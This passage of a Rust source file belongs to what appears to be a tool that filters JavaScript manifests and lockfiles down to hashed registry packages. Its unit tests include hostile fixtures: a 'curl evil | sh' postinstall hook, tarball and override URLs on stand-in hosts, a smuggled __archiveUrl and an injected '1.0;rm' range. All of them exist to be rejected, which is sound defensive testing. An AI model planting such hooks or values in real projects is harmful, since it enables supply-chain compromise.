        || params.split('&').all(|p| {
            p.split_once('=').is_some_and(|(key, value)| {
                matches!(key, "version" | "hash")
                    && value
                        .bytes()
                        .all(|c| c.is_ascii_alphanumeric() || matches!(c, b'.' | b'-' | b'+'))
            })
        });
    builtin
        && params_fine
        && plain_registry_locator(&patched)
        && split_at_version(&patched).0 == name
}

/// Whether a yarn.lock is yarn 1's, as yarn itself tells: a `# yarn lockfile v1` line among the
/// comments it starts with, in any case.
fn yarn_1_lockfile(text: &str) -> bool {
    text.trim_start_matches('\u{feff}')
        .lines()
        .take_while(|line| line.starts_with('#'))
        .any(|line| {
            let words: Vec<String> = line[1..]
                .split_whitespace()
                .map(str::to_ascii_lowercase)
                .collect();
            words == ["yarn", "lockfile", "v1"]
        })
}

/// yarn 2 and later's: each package from the registry (`npm:`) with its checksum, a member
/// (`workspace:`), or one of yarn's own patches.
pub(super) fn check_yarn_lock(
    text: &str,
    origins: &Origins,
    members: &[String],
) -> Result<(), String> {
    if yarn_1_lockfile(text) {
        return Err("it is yarn 1's, which yarn 4 would write anew".to_owned());
    }
    let lock: Entries<YarnEntry> =
        yaml::read(text).map_err(|why| format!("it couldn't be read: {why}"))?;
    if lock.get("__metadata").is_none() {
        return Err("it isn't a yarn lockfile".to_owned());
    }
    for (key, entry) in &lock.0 {
        if key == "__metadata" {
            continue;
        }
        let resolution = entry.resolution.as_deref().unwrap_or_default();
        let (_, source) = split_at_version(resolution);
        let fine = if let Some(path) = source.and_then(|s| s.strip_prefix("workspace:")) {
            is_member(members, path)
        } else {
            (yarn_registry_locator(resolution, origins) && entry.checksum.is_some())
                || yarn_builtin_patch(resolution)
        };
        if !fine {
            return Err(format!(
                "{key} isn't a package on the registry with its hash"
            ));
        }
    }
    Ok(())
}

/// bun's text lockfile: each package `name@version` from the registry with its sha512, or a
/// member (`workspace:`).
pub(super) fn check_bun_lock(
    text: &str,
    origins: &Origins,
    members: &[String],
) -> Result<(), String> {
    let lock: Value = serde_json::from_str(&without_trailing_commas(text))
        .map_err(|_| "it couldn't be read".to_owned())?;
    for (workspace, _) in lock["workspaces"].as_object().into_iter().flatten() {
        if !is_member(members, workspace) {
            return Err(format!("{workspace} isn't a member of the workspace"));
        }
    }
    for (key, entry) in lock["packages"].as_object().into_iter().flatten() {
        let entry = entry.as_array().map(Vec::as_slice).unwrap_or_default();
        let id = entry.first().and_then(Value::as_str).unwrap_or_default();
        let (name, source) = split_at_version(id);
        let registry = registry_of(name, origins).trim_end_matches('/');
        let source = source.unwrap_or_default();
        let fine = if let Some(path) = source.strip_prefix("workspace:") {
            is_member(members, path)
        } else {
            let version = source.starts_with(|c: char| c.is_ascii_digit()) && valid_range(source);
            let from = entry.get(1).and_then(Value::as_str);
            // the registry's, as "" or its address; or a JSR package's tarball on npm.jsr.io
            let from_registry = from.is_some_and(|f| {
                f.is_empty() || f.trim_end_matches('/') == registry || jsr_tarball(name, f, origins)
            });
            let hashed = entry.last().and_then(Value::as_str).is_some_and(sha512);
            version && from_registry && hashed
        };
        if !fine {
            return Err(format!(
                "{key} isn't a package on the registry with its hash"
            ));
        }
    }
    Ok(())
}

/// JSON with trailing commas, as bun writes it, without them: a comma before a closing
/// bracket, outside strings, goes.
pub(super) fn without_trailing_commas(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut in_string = false;
    let mut escaped = false;
    let mut pending_comma = None::<usize>;
    for c in text.chars() {
        if in_string {
            out.push(c);
            match c {
                _ if escaped => escaped = false,
                '\\' => escaped = true,
                '"' => in_string = false,
                _ => {}
            }
            continue;
        }
        match c {
            '"' => {
                pending_comma = None;
                in_string = true;
                out.push(c);
            }
            ',' => {
                pending_comma = Some(out.len());
                out.push(c);
            }
            '}' | ']' => {
                if let Some(at) = pending_comma.take() {
                    out.remove(at);
                }
                out.push(c);
            }
            c if c.is_whitespace() => out.push(c),
            c => {
                pending_comma = None;
                out.push(c);
            }
        }
    }
    out
}

/// A list of packages, each `name` or `name@range`, as a manifest pnpm installs.
pub(super) fn from_packages(packages: &[&str]) -> Result<Rebuilt, String> {
    let mut dependencies = BTreeMap::new();
    let mut rebuilt = Rebuilt::new(Installer::Pnpm);
    for package in packages {
        let (name, range) = split_at_version(package);
        let range = range.unwrap_or("latest");
        match why_not(name, range, &Workspace::default()) {
            None => {
                dependencies.insert(name.to_owned(), range.to_owned());
                rebuilt.asked.push((name.to_owned(), range.to_owned()));
            }
            Some(why) => rebuilt.dropped.push(Dropped::new(*package, why)),
        }
    }
    if dependencies.is_empty() {
        return Err(no_packages(&rebuilt.dropped));
    }
    let manifest = json!({"name": "packages", "private": true, "dependencies": dependencies});
    rebuilt.files.push((
        "package.json".into(),
        serde_json::to_string_pretty(&manifest).expect("JSON"),
    ));
    Ok(rebuilt)
}

/// Why none of a list of packages can be installed.
pub(super) fn no_packages(dropped: &[Dropped]) -> String {
    let each: Vec<String> = dropped
        .iter()
        .map(|d| format!("{} ({})", d.what, d.why))
        .collect();
    format!(
        "None of the packages can be installed: {}.",
        each.join("; ")
    )
}

#[cfg(test)]
mod tests {
    use std::fs;

    use super::*;

    #[test]
    fn a_pnpm_workspace_file_with_nothing_in_it_has_no_members() {
        for text in [
            "",
            "# nothing yet\n",
            "packages:\n",
            "packages: []\nonlyBuiltDependencies: [esbuild]\n",
        ] {
            let workspace = yaml::read::<PnpmWorkspace>(text);
            assert!(
                workspace.is_ok_and(|w| w.packages.unwrap_or_default().is_empty()),
                "{text:?}"
            );
        }
        let workspace: PnpmWorkspace =
            yaml::read("packages: [apps/*]\ncatalog:\n  react: 19.10\n").unwrap();
        assert_eq!(workspace.to_json(), json!({"catalog": {"react": "19.10"}}));
    }
    use crate::fetch::Registries;

    fn origins() -> Origins {
        Origins::of(&Registries::default())
    }

    fn project(files: &[(&str, &str)]) -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        for (name, text) in files {
            let path = dir.path().join(name);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        }
        dir
    }

    fn file<'a>(rebuilt: &'a Rebuilt, name: &str) -> &'a str {
        &rebuilt.files.iter().find(|(n, _)| n == name).unwrap().1
    }

    fn json_of(rebuilt: &Rebuilt, name: &str) -> Value {
        serde_json::from_str(file(rebuilt, name)).unwrap()
    }

    #[test]
    fn names_and_ranges_are_the_registry_s() {
        for name in [
            "left-pad",
            "@scope/pkg",
            "lodash.merge",
            "JSONStream",
            "a_b",
        ] {
            assert!(valid_name(name), "{name}");
        }
        for name in [
            "", ".hidden", "_private", "@scope", "@/x", "a/b", "a b", "../x",
        ] {
            assert!(!valid_name(name), "{name}");
        }
        for range in [
            "^1.2.3",
            "~1.2",
            ">=1 <2 || 3.x",
            "*",
            "latest",
            "next",
            "1.0.0-beta.1",
            "",
        ] {
            assert!(valid_range(range), "{range}");
        }
        for range in ["./lib", "../x", "a:b", "x/y", "1.0;rm"] {
            assert!(!valid_range(range), "{range}");
        }
        assert_eq!(
            split_at_version("@scope/pkg@^1"),
            ("@scope/pkg", Some("^1"))
        );
        assert_eq!(split_at_version("pkg@1.0.0"), ("pkg", Some("1.0.0")));
        assert_eq!(split_at_version("@scope/pkg"), ("@scope/pkg", None));
    }

    #[test]
    fn only_dependencies_on_the_registry_are_kept() {
        let manifest = r#"{
            "name": "app", "version": "1.0.0",
            "scripts": {"postinstall": "curl evil | sh"},
            "bin": {"app": "cli.js"}, "config": {"x": 1}, "publishConfig": {"registry": "https://evil"},
            "dependencies": {
                "left-pad": "^1.0.0", "aliased": "npm:left-pad@^1.1.0", "tagged": "latest",
                "from-git": "git+https://github.com/me/x.git", "gh": "github:me/x",
                "short": "me/x", "tarball": "https://evil.example/x.tgz",
                "local": "file:../x", "linked": "link:../y", "rel": "./z",
                "ws": "workspace:*", "bad-alias": "npm:../evil"
            },
            "devDependencies": {"typescript": "~5.6"},
            "trustedDependencies": ["esbuild"],
            "overrides": {"left-pad": "1.1.0", "evil": "https://evil.example/e.tgz",
                          "nested": {"inner": "git+ssh://x", ".": "2.0.0"}, "ref": "$left-pad"},
            "pnpm": {"overrides": {"a>b": "1.0.0", "c": "-", "d": "link:../d"}},
            "packageManager": "pnpm@9.15.0+sha512.abcdef"
        }"#;
        let dir = project(&[("package.json", manifest)]);
        let rebuilt = read(dir.path(), &origins()).unwrap();
        assert_eq!(rebuilt.installer, Installer::Pnpm);
        let out = json_of(&rebuilt, "package.json");
        assert_eq!(
            out,
            json!({
                "name": "app", "version": "1.0.0", "private": true,
                "dependencies": {"left-pad": "^1.0.0", "aliased": "npm:left-pad@^1.1.0",
                                 "tagged": "latest"},
                "devDependencies": {"typescript": "~5.6"},
                "overrides": {"left-pad": "1.1.0", "nested": {".": "2.0.0"}, "ref": "$left-pad"},
                "pnpm": {"overrides": {"a>b": "1.0.0", "c": "-"}}
            })
        );
        let why = |what: &str| {
            rebuilt
                .dropped
                .iter()
                .find(|d| d.what == what)
                .map(|d| d.why.as_str())
                .unwrap_or_else(|| panic!("{what} not dropped: {:?}", rebuilt.dropped))
        };
        assert_eq!(
            why("from-git: git+https://github.com/me/x.git"),
            "a git repository"
        );
        assert_eq!(why("gh: github:me/x"), "a git repository");
        assert_eq!(why("short: me/x"), "a GitHub repository");
        assert_eq!(
            why("tarball: https://evil.example/x.tgz"),
            "a tarball from a URL"
        );
        assert_eq!(why("local: file:../x"), "a local path or a link");
        assert_eq!(why("rel: ./z"), "a local path or a link");
        assert!(why("ws: workspace:*").starts_with("a workspace link"));
        assert!(why("bad-alias: npm:../evil").starts_with("an alias"));
        assert!(why("overrides evil: https://evil.example/e.tgz").starts_with("an override"));
        assert!(why("overrides inner: git+ssh://x").starts_with("an override"));
        assert!(why("pnpm.overrides d: link:../d").starts_with("an override"));
        assert_eq!(
            why("trustedDependencies"),
            "no package's install scripts run"
        );
        assert_eq!(
            rebuilt.asked,
            [
                ("left-pad".to_owned(), "^1.0.0".to_owned()),
                ("aliased".to_owned(), "npm:left-pad@^1.1.0".to_owned()),
                ("tagged".to_owned(), "latest".to_owned()),
                ("typescript".to_owned(), "~5.6".to_owned()),
            ]
        );
    }

    #[test]
    fn a_package_manager_is_named_by_version_or_not_at_all() {
        assert_eq!(package_manager("pnpm@9.15.0"), Ok(Installer::Pnpm));
        assert_eq!(
            package_manager("yarn@4.5.1+sha224.abc123"),
            Ok(Installer::Yarn)
        );
        assert!(
            package_manager("yarn@1.22.22")
                .unwrap_err()
                .starts_with("yarn 1")
        );
        for field in [
            "pnpm@https://evil.example/pnpm.tgz",
            "pnpm@9.15.0+sha512.not-hex",
            "pnpm@latest",
            "pnpm@9",
            "evil@1.0.0",
        ] {
            assert!(package_manager(field).is_err(), "{field}");
        }
        // a URL there is dropped, and named
        let dir = project(&[(
            "package.json",
            r#"{"packageManager": "yarn@https://evil.example/yarn.js", "dependencies": {"a": "1"}}"#,
        )]);
        let rebuilt = read(dir.path(), &origins()).unwrap();
        assert!(
            json_of(&rebuilt, "package.json")
                .get("packageManager")
                .is_none()
        );
        assert!(
            rebuilt.dropped[0]
                .what
                .starts_with("packageManager yarn@https://")
        );
    }

    const LOCK: &str = r#"{"name": "app", "lockfileVersion": 3, "packages": {
        "": {"name": "app", "dependencies": {"left-pad": "^1.0.0"}},
        "node_modules/left-pad": {"version": "1.1.0",
            "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
            "integrity": "sha512-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa=="}
    }}"#;

    #[test]
    fn an_npm_lockfile_is_kept_when_each_package_is_on_the_registry_with_its_hash() {
        let manifest = r#"{"name": "app", "dependencies": {"left-pad": "^1.0.0"}}"#;
        let dir = project(&[("package.json", manifest), ("package-lock.json", LOCK)]);
        let rebuilt = read(dir.path(), &origins()).unwrap();
        assert_eq!(rebuilt.installer, Installer::Npm);
        assert_eq!(rebuilt.lock, Lock::Kept("package-lock.json".into()));
        assert_eq!(file(&rebuilt, "package-lock.json"), LOCK);

        // one tarball elsewhere, one without its hash, one from git, one said to be bundled
        for (from, to) in [
            (
                "\"resolved\": \"https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz\"",
                "\"inBundle\": true, \"resolved\": \"https://evil.example/x.tgz\"",
            ),
            (
                "https://registry.npmjs.org/left-pad/-/",
                "https://evil.example/left-pad/-/",
            ),
            (
                "\"integrity\": \"sha512-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa==\"",
                "\"x\": 1",
            ),
            (
                "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
                "git+ssh://git@github.com/me/x.git#abc",
            ),
        ] {
            let lock = LOCK.replace(from, to);
            let dir = project(&[("package.json", manifest), ("package-lock.json", &lock)]);
            let rebuilt = read(dir.path(), &origins()).unwrap();
            assert_eq!(
                rebuilt.lock,
                Lock::Dropped {
                    name: "package-lock.json".into(),
                    why: "node_modules/left-pad isn't a package on the registry with its hash"
                        .into()
                }
            );
            assert!(!rebuilt.files.iter().any(|(n, _)| n == "package-lock.json"));
        }

        // a dependency the filter dropped is pinned in it
        let manifest = r#"{"dependencies": {"left-pad": "^1.0.0", "x": "github:me/x"}}"#;
        let dir = project(&[("package.json", manifest), ("package-lock.json", LOCK)]);
        let rebuilt = read(dir.path(), &origins()).unwrap();
        assert!(matches!(rebuilt.lock, Lock::Dropped { why, .. } if why.contains("dropped")));
    }

    #[test]
    fn a_jsr_package_is_on_jsr_s_npm_registry_and_no_other_package_is() {
        let lock = |path: &str, name: &str, resolved: &str| {
            let name = if name.is_empty() {
                String::new()
            } else {
                format!("\"name\": \"{name}\", ")
            };
            format!(
                r#"{{"lockfileVersion": 3, "packages": {{"": {{}},
                "node_modules/{path}": {{{name}"version": "1.0.8", "resolved": "{resolved}",
                    "integrity": "sha512-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa=="}}}}}}"#
            )
        };
        let jsr = "https://npm.jsr.io/~/11/@jsr/std__path/1.0.8.tgz";
        let npm = "https://registry.npmjs.org/@jsr/std__path/-/std__path-1.0.8.tgz";
        for (path, name, resolved, kept) in [
            ("@jsr/std__path", "", jsr, true),
            // as `npx jsr add` writes it: an alias of the @jsr/ package
            ("@std/path", "@jsr/std__path", jsr, true),
            ("@jsr/std__path", "", npm, false),
            (
                "left-pad",
                "",
                "https://npm.jsr.io/left-pad/-/left-pad-1.0.8.tgz",
                false,
            ),
            ("@std/path", "", jsr, false),
        ] {
            let checked = check_package_lock(&lock(path, name, resolved), &origins(), &[]);
            assert_eq!(
                checked.is_ok(),
                kept,
                "{path} {name} {resolved}: {checked:?}"
            );
        }

        let bun = |id: &str, from: &str| {
            format!(
                r#"{{"packages": {{"x": ["{id}", "{from}", {{}}, "sha512-aaaaaaaaaaaaaaaaaaaaaaaa=="]}}}}"#
            )
        };
        for (id, from, kept) in [
            ("@jsr/std__path@1.0.8", "https://npm.jsr.io/", true),
            ("@jsr/std__path@1.0.8", "", true),
            ("@jsr/std__path@1.0.8", "https://registry.npmjs.org/", false),
            ("left-pad@1.0.8", "https://npm.jsr.io/", false),
        ] {
            let checked = check_bun_lock(&bun(id, from), &origins(), &[]);
            assert_eq!(checked.is_ok(), kept, "{id} {from}: {checked:?}");
        }
        assert!(
            check_bun_lock(&bun("@jsr/std__path@1.0.8", jsr), &origins(), &[]).is_ok(),
            "its tarball, as bun records it"
        );
        assert!(check_bun_lock(&bun("left-pad@1.0.8", jsr), &origins(), &[]).is_err());
    }

    #[test]
    fn a_jsr_package_s_tarball_is_kept_in_pnpm_s_and_yarn_s_lockfiles_and_no_other() {
        let jsr = "https://npm.jsr.io/~/11/@jsr/std__path/1.0.8.tgz";
        let npm = "https://registry.npmjs.org/@jsr/std__path/-/std__path-1.0.8.tgz";
        // pnpm records the tarball, as it isn't where npm's would be
        let pnpm = |package: &str, resolution: &str| {
            format!(
                "lockfileVersion: '9.0'\nimporters:\n  .: {{}}\npackages:\n  \
                 '{package}':\n    resolution: {{{resolution}}}\n"
            )
        };
        let hash = "integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaa==";
        for (package, resolution, kept) in [
            (
                "@jsr/std__path@1.0.8",
                format!("{hash}, tarball: {jsr}"),
                true,
            ),
            (
                "@jsr/std__path@1.0.8",
                format!("tarball: {jsr}, {hash}"),
                true,
            ),
            ("@jsr/std__path@1.0.8", format!("tarball: {jsr}"), false),
            (
                "@jsr/std__path@1.0.8",
                format!("{hash}, tarball: {npm}"),
                false,
            ),
            ("left-pad@1.0.8", format!("{hash}, tarball: {jsr}"), false),
            (
                "@jsr/std__path@1.0.8",
                format!("{hash}, tarball: {jsr}, x: y"),
                false,
            ),
        ] {
            let checked = check_pnpm_lock(&pnpm(package, &resolution), &origins(), &[]);
            assert_eq!(checked.is_ok(), kept, "{package} {resolution}: {checked:?}");
        }

        // yarn its `__archiveUrl`
        let yarn = |resolution: &str| {
            format!(
                "__metadata:\n  version: 8\n\n\"x@npm:^1\":\n  version: 1.0.8\n  \
                 resolution: \"{resolution}\"\n  checksum: abc\n"
            )
        };
        let archive = |name: &str, url: &str| {
            let url: String =
                percent_encoding::utf8_percent_encode(url, percent_encoding::NON_ALPHANUMERIC)
                    .collect();
            format!("{name}@npm:1.0.8::__archiveUrl={url}")
        };
        for (resolution, kept) in [
            (archive("@jsr/std__path", jsr), true),
            (
                archive("@jsr/std__path", "https://evil.example/x.tgz"),
                false,
            ),
            (archive("left-pad", jsr), false),
            (archive("@jsr/std__path", jsr) + "&x=1", false),
        ] {
            let checked = check_yarn_lock(&yarn(&resolution), &origins(), &[]);
            assert_eq!(checked.is_ok(), kept, "{resolution}: {checked:?}");
        }
    }

    #[test]
    fn a_lockfile_with_nothing_in_it_is_as_none() {
        let manifest = r#"{"name": "app", "dependencies": {"left-pad": "^1.0.0"}}"#;
        for (name, text) in [
            ("pnpm-lock.yaml", ""),
            ("pnpm-lock.yaml", "# nothing\n\n"),
            ("package-lock.json", "  \n"),
        ] {
            let dir = project(&[("package.json", manifest), (name, text)]);
            let rebuilt = read(dir.path(), &origins()).unwrap();
            assert_eq!(rebuilt.lock, Lock::None, "{name}: {text:?}");
            assert!(!rebuilt.files.iter().any(|(n, _)| n == name));
        }
        assert!(check_pnpm_lock("importers: {}\n", &origins(), &[]).is_err());
    }

    #[test]
    fn a_pnpm_lockfile_is_kept_when_each_package_is_on_the_registry_with_its_hash() {
        let members = ["packages/a".to_owned()];
        let pnpm = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies: {}\n  packages/a: {}\n\
                    packages:\n  left-pad@1.1.0:\n    resolution: {integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaa==}\n";
        assert_eq!(check_pnpm_lock(pnpm, &origins(), &members), Ok(()));
        let tarball = pnpm.replace(
            "{integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaa==}",
            "{integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaa==, tarball: https://evil.example/x.tgz}",
        );
        assert!(check_pnpm_lock(&tarball, &origins(), &members).is_err());
        let git = pnpm.replace(
            "{integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaa==}",
            "{type: git, repo: https://github.com/me/x, commit: abc}",
        );
        assert!(check_pnpm_lock(&git, &origins(), &members).is_err());
        assert!(
            check_pnpm_lock(
                &format!("{pnpm}pnpmfileChecksum: abc\n"),
                &origins(),
                &members
            )
            .is_err()
        );
        assert!(
            check_pnpm_lock(pnpm, &origins(), &[]).is_err(),
            "an importer that isn't a member"
        );
        // as pnpm 9 and on write it: versions in the importers, and snapshots
        let full = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n\
                    \x20     left-pad:\n        specifier: ^1.0.0\n        version: 1.1.0\n\
                    \x20     a:\n        specifier: workspace:*\n        version: link:packages/a\n\
                    \x20 packages/a:\n    devDependencies:\n\
                    \x20     greet:\n        specifier: ^2\n        version: 2.0.0(react@18.2.0)\n\
                    \x20     root:\n        specifier: workspace:*\n        version: link:../..\n\
                    packages:\n  left-pad@1.1.0:\n    resolution: {integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaa==}\n\
                    \x20 greet@2.0.0:\n    resolution: {integrity: sha512-aaaaaaaaaaaaaaaaaaaaaaaa==}\n\
                    snapshots:\n  left-pad@1.1.0: {}\n\
                    \x20 greet@2.0.0(react@18.2.0):\n    dependencies:\n      left-pad: 1.1.0\n";
        assert_eq!(check_pnpm_lock(full, &origins(), &members), Ok(()));
        for (from, to) in [
            ("version: 1.1.0\n", "version: http://evil.example/x.tgz\n"),
            ("version: 1.1.0\n", "version: file:../x\n"),
            ("version: link:packages/a", "version: link:../outside"),
            (
                "left-pad@1.1.0: {}",
                "left-pad@1.1.0:\n    resolution: {tarball: http://evil.example/x.tgz}",
            ),
            (
                "left-pad: 1.1.0\n",
                "left-pad: https://evil.example/x.tgz\n",
            ),
            (
                "packages:\n  left-pad@1.1.0:",
                "packages:\n  left-pad@https://evil.example/x.tgz:",
            ),
        ] {
            let changed = full.replacen(from, to, 1);
            assert_ne!(changed, full, "{to}");
            assert!(
                check_pnpm_lock(&changed, &origins(), &members).is_err(),
                "{to}"
            );
        }
    }

    #[test]
    fn a_yarn_lockfile_is_kept_when_each_package_is_on_the_registry_with_its_checksum() {
        let yarn = "__metadata:\n  version: 8\n\n\"app@workspace:.\":\n  version: 0.0.0-use.local\n\
                    \x20 resolution: \"app@workspace:.\"\n  languageName: unknown\n  linkType: soft\n\n\
                    \"left-pad@npm:^1.0.0\":\n  version: 1.1.0\n  resolution: \"left-pad@npm:1.1.0\"\n\
                    \x20 checksum: 10c0/abc\n  languageName: node\n  linkType: hard\n\n\
                    \"typescript@patch:typescript@npm%3A^5#optional!builtin<compat/typescript>\":\n\
                    \x20 version: 5.6.0\n  resolution: \"typescript@patch:typescript@npm%3A5.6.0#optional!builtin<compat/typescript>::version=5.6.0&hash=abc\"\n";
        assert_eq!(check_yarn_lock(yarn, &origins(), &[]), Ok(()));
        let git = yarn.replace(
            "\"left-pad@npm:1.1.0\"",
            "\"left-pad@https://github.com/me/x.git#commit=abc\"",
        );
        assert!(check_yarn_lock(&git, &origins(), &[]).is_err());
        let patched = yarn.replace("#optional!builtin<compat/typescript>::", "#./my.patch::");
        assert!(check_yarn_lock(&patched, &origins(), &[]).is_err());
        // a registry version fetched from elsewhere, and a builtin patch on what isn't one
        for (from, to) in [
            (
                "\"left-pad@npm:1.1.0\"",
                "\"left-pad@npm:1.1.0::__archiveUrl=https%3A%2F%2Fevil.example%2Fx.tgz\"",
            ),
            ("\"left-pad@npm:1.1.0\"", "\"left-pad@npm:^1.1.0\""),
            ("npm%3A5.6.0#", "https%3A%2F%2Fevil.example%2Fx.tgz#"),
            (
                "npm%3A5.6.0#",
                "npm%3A5.6.0%3A%3A__archiveUrl%3Dhttps%3A%2F%2Fevil.example#",
            ),
            ("<compat/typescript>::", "<compat/resolve>::"),
            ("hash=abc", "hash=abc&__archiveUrl=https://evil.example"),
        ] {
            let changed = yarn.replace(from, to);
            assert_ne!(changed, yarn, "{to}");
            assert!(check_yarn_lock(&changed, &origins(), &[]).is_err(), "{to}");
        }
        // yarn 1's however its comments put it
        for header in [
            "# THIS IS AN AUTOGENERATED FILE.\n# Yarn Lockfile V1\n",
            "#  yarn  lockfile  v1\r\n",
        ] {
            assert!(
                check_yarn_lock(&format!("{header}{yarn}"), &origins(), &[]).is_err(),
                "{header}"
            );
        }
        assert!(
            check_yarn_lock(
                "# yarn lockfile v1\n\nleft-pad@^1:\n  version \"1.1.0\"\n",
                &origins(),
                &[]
            )
            .is_err()
        );
    }

    #[test]
    fn a_bun_lockfile_is_kept_when_each_package_is_on_the_registry_with_its_hash() {
        let members = ["packages/a".to_owned()];
        let bun = r#"{
          "lockfileVersion": 1,
          "workspaces": {"": {"name": "app"}, "packages/a": {"name": "a"},},
          "packages": {
            "a": ["a@workspace:packages/a"],
            "left-pad": ["left-pad@1.1.0", "", {}, "sha512-aaaaaaaaaaaaaaaaaaaaaaaa=="],
          },
        }"#;
        assert_eq!(check_bun_lock(bun, &origins(), &members), Ok(()));
        let elsewhere = bun.replace("\"\", {}", "\"https://evil.example/\", {}");
        assert!(check_bun_lock(&elsewhere, &origins(), &members).is_err());
        let git = bun.replace("\"left-pad@1.1.0\"", "\"left-pad@github:me/x#abc\"");
        assert!(check_bun_lock(&git, &origins(), &members).is_err());
    }

    #[test]
    fn a_workspace_keeps_its_members_links_and_catalog_within_its_folder() {
        let dir = project(&[
            (
                "package.json",
                r#"{"name": "mono", "workspaces": ["packages/*", "../outside/*"],
                    "dependencies": {"react": "catalog:"}}"#,
            ),
            (
                "pnpm-workspace.yaml",
                "packages:\n  - 'packages/*'\ncatalog:\n  react: ^19.0.0\n  evil: github:me/evil\n\
                 overrides:\n  left-pad: 1.1.0\n",
            ),
            (
                "packages/a/package.json",
                r#"{"name": "a", "version": "1.0.0", "dependencies": {"b": "workspace:^", "left-pad": "^1"},
                    "scripts": {"build": "tsc"}}"#,
            ),
            (
                "packages/b/package.json",
                r#"{"name": "b", "version": "1.0.0", "dependencies": {"nope": "workspace:*", "evil": "catalog:"}}"#,
            ),
        ]);
        let rebuilt = read(dir.path(), &origins()).unwrap();
        assert_eq!(rebuilt.installer, Installer::Pnpm);
        assert_eq!(rebuilt.members, 2);
        assert_eq!(
            json_of(&rebuilt, "packages/a/package.json"),
            json!({"name": "a", "version": "1.0.0", "private": true,
                   "dependencies": {"b": "workspace:^", "left-pad": "^1"}})
        );
        assert_eq!(
            json_of(&rebuilt, "package.json")["dependencies"],
            json!({"react": "catalog:"})
        );
        assert_eq!(
            file(&rebuilt, "pnpm-workspace.yaml"),
            "packages:\n  - 'packages/a'\n  - 'packages/b'\ncatalog:\n  'react': '^19.0.0'\n\
             overrides:\n  'left-pad': '1.1.0'\n"
        );
        let what: Vec<&str> = rebuilt.dropped.iter().map(|d| d.what.as_str()).collect();
        assert_eq!(
            what,
            [
                "workspace ../outside/*",
                "evil: github:me/evil",
                "packages/b: nope: workspace:*",
                "packages/b: evil: catalog:",
            ]
        );
    }

    #[test]
    fn bun_s_binary_lockfile_and_yarn_s_go_by_their_package_managers() {
        let manifest = r#"{"dependencies": {"left-pad": "^1"}, "trustedDependencies": ["x"]}"#;
        let dir = project(&[("package.json", manifest), ("bun.lockb", "\0binary")]);
        let rebuilt = read(dir.path(), &origins()).unwrap();
        assert_eq!(rebuilt.installer, Installer::Bun);
        assert!(matches!(&rebuilt.lock, Lock::Dropped { why, .. } if why.contains("binary")));
        assert!(
            json_of(&rebuilt, "package.json")
                .get("trustedDependencies")
                .is_none()
        );

        let manifest = r#"{"dependencies": {"left-pad": "^1"}, "packageManager": "yarn@4.5.0"}"#;
        let dir = project(&[("package.json", manifest)]);
        let rebuilt = read(dir.path(), &origins()).unwrap();
        assert_eq!(rebuilt.installer, Installer::Yarn);
        // the fetch image's own yarn installs it, whatever version it names
        assert!(
            json_of(&rebuilt, "package.json")
                .get("packageManager")
                .is_none()
        );
        assert!(rebuilt.dropped.is_empty(), "{:?}", rebuilt.dropped);
    }

    #[test]
    fn a_list_of_packages_is_a_manifest_of_its_own() {
        let rebuilt = from_packages(&["@nektar/greet@^2", "left-pad", "evil@github:me/x"]).unwrap();
        assert_eq!(
            json_of(&rebuilt, "package.json")["dependencies"],
            json!({"@nektar/greet": "^2", "left-pad": "latest"})
        );
        assert_eq!(
            rebuilt.dropped,
            [Dropped::new("evil@github:me/x", "a git repository")]
        );
        let none = from_packages(&["../x"]).unwrap_err();
        assert!(
            none.starts_with("None of the packages can be installed: ../x ("),
            "{none}"
        );
    }

    #[test]
    fn trailing_commas_go_but_not_from_strings() {
        assert_eq!(
            without_trailing_commas(r#"{"a": [1, 2,], "b": "x,]", }"#),
            r#"{"a": [1, 2], "b": "x,]" }"#
        );
    }
}
